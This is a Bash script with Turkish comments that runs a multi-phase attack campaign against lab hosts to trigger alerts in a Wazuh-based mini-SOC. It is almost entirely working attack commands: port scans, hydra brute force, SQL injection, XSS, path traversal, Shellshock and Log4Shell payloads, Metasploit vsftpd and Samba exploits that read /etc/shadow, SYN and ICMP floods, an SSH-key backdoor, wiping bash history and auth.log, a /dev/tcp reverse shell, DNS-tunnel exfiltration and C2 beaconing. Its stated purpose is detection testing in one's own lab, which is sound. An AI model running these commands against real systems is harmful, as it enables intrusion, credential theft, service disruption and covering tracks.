#!/bin/bash
# =====================================================================
#  Mahir Mini-SOC - TAM KAPSAMLI SALDIRI KAMPANYASI (SADECE kendi lab'inda!)
#  Hedefler: Metasploitable 192.168.1.152 | Ubuntu 192.168.1.151:2222
#  Tetikler: Kesif, Brute, Web, Exploit, DoS, Privesc, Kalicilik,
#            Iz temizleme, DNS tunnel, C2/Beaconing, Reverse shell + KORELASYON
#  ONERI: Kali'de once 2 dinleyici ac:  nc -lvnp 4444   ve   python3 -m http.server 8080
# =====================================================================
META=192.168.1.152
UBU=192.168.1.151
USSH=2222
KALI=192.168.1.122

say(){ echo -e "\n\033[1;33m######## $1 ########\033[0m"; }
for t in nmap hydra curl hping3 sshpass msfconsole; do command -v $t >/dev/null || echo "[!] $t yok -> sudo apt install -y $t"; done
printf "123456\npassword\nadmin\nCHANGE_ME_LAB_PASS\nroot\ntoor\nmsfadmin\n" > /tmp/pw.txt
printf "root\nadmin\nmsfadmin\nuser\ndestek\n" > /tmp/user.txt

say "FAZ 1/6 - KESIF (iki hedef)"
nmap -sS -T4 -p 1-1000 $META
nmap -sV --script=http-enum -p 80 $META
nmap -sN -p 1-200 $META; nmap -sF -p 1-200 $META; nmap -sX -p 1-200 $META; nmap -sU -p 1-100 $META
nmap -sS -T4 -p 1-1000,2222 $UBU

say "FAZ 2/6 - BRUTE FORCE"
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f ftp://$META 2>/dev/null
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f ssh://$META 2>/dev/null
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f telnet://$META 2>/dev/null
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f mysql://$META 2>/dev/null
hydra -l destek -P /tmp/pw.txt -t 4 -f ssh://$UBU:$USSH 2>/dev/null

say "FAZ 3/6 - WEB SALDIRILARI (Metasploitable)"
curl -s -m5 "http://$META/mutillidae/index.php?page=login.php&user=admin'+OR+'1'='1" >/dev/null
curl -s -m5 "http://$META/?id=1+UNION+SELECT+user,password+FROM+users--+-" >/dev/null
curl -s -m5 "http://$META/?id=1+AND+sleep(5)+information_schema" >/dev/null
curl -s -m5 "http://$META/?q=<script>alert(document.cookie)</script>" >/dev/null
curl -s -m5 "http://$META/mutillidae/index.php?page=../../../../../etc/passwd" >/dev/null
curl -s -m5 "http://$META/?file=/etc/shadow" >/dev/null
curl -s -m5 "http://$META/dvwa/vulnerabilities/exec/?ip=127.0.0.1;cat%20/etc/passwd" >/dev/null
curl -s -m5 -H "User-Agent: () { :; }; /bin/cat /etc/passwd" "http://$META/cgi-bin/status" >/dev/null
curl -s -m5 -H 'X-Api: ${jndi:ldap://'"$KALI"'/a}' "http://$META/" >/dev/null

say "FAZ 4/6 - EXPLOIT (Metasploit: vsftpd + Samba)"
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS $META; set payload cmd/unix/reverse; set LHOST $KALI; set ExitOnSession true; run; sleep 3; sessions -C 'id; cat /etc/shadow'; exit -y" 2>/dev/null
msfconsole -q -x "use exploit/multi/samba/usermap_script; set RHOSTS $META; set payload cmd/unix/reverse; set LHOST $KALI; set ExitOnSession true; run; sleep 3; sessions -C 'id; uname -a'; exit -y" 2>/dev/null

say "FAZ 5/6 - DoS (SYN flood + ICMP flood)"
sudo timeout 6 hping3 -S --flood -p 80 $META 2>/dev/null
sudo timeout 6 hping3 -S --flood -p 445 $UBU 2>/dev/null
sudo timeout 6 ping -f $META 2>/dev/null

say "FAZ 6/6 - UBUNTU POST-EXPLOITATION"
sshpass -p 'CHANGE_ME_LAB_PASS' ssh -p $USSH -o StrictHostKeyChecking=no destek@$UBU 'bash -s' << 'POST'
echo "[*] privesc"; sudo /usr/bin/find /etc/hostname -exec id \;
echo "[*] kalicilik"; mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-rsa AAAAB3-SALDIRGAN kali@c2' >> ~/.ssh/authorized_keys
echo "[*] iz temizleme"; cat /dev/null > ~/.bash_history
echo loot > /tmp/loot.txt && shred -u /tmp/loot.txt
sudo /usr/bin/find /etc/hostname -exec truncate -s 0 /var/log/auth.log \;
echo "[*] reverse shell denemesi"; timeout 3 bash -c 'bash -i >& /dev/tcp/192.168.1.122/4444 0>&1' 2>/dev/null
echo "[*] DNS tunneling"; for i in $(seq 1 60); do S=$(head -c 40 /dev/urandom | xxd -p | tr -d '\n'); dig +short "$S.exfil.saldirgan-c2.com" @8.8.8.8 >/dev/null; done
echo "[*] C2 beaconing"; curl -s -A "meterpreter" http://192.168.1.122:8080/ >/dev/null 2>&1
for i in $(seq 1 20); do curl -s http://192.168.1.122:8080/ >/dev/null 2>&1; sleep 2; done
echo "[*] ubuntu tarafi bitti"
POST

say "KAMPANYA BITTI -> Wazuh paneli (Last 30 min)"
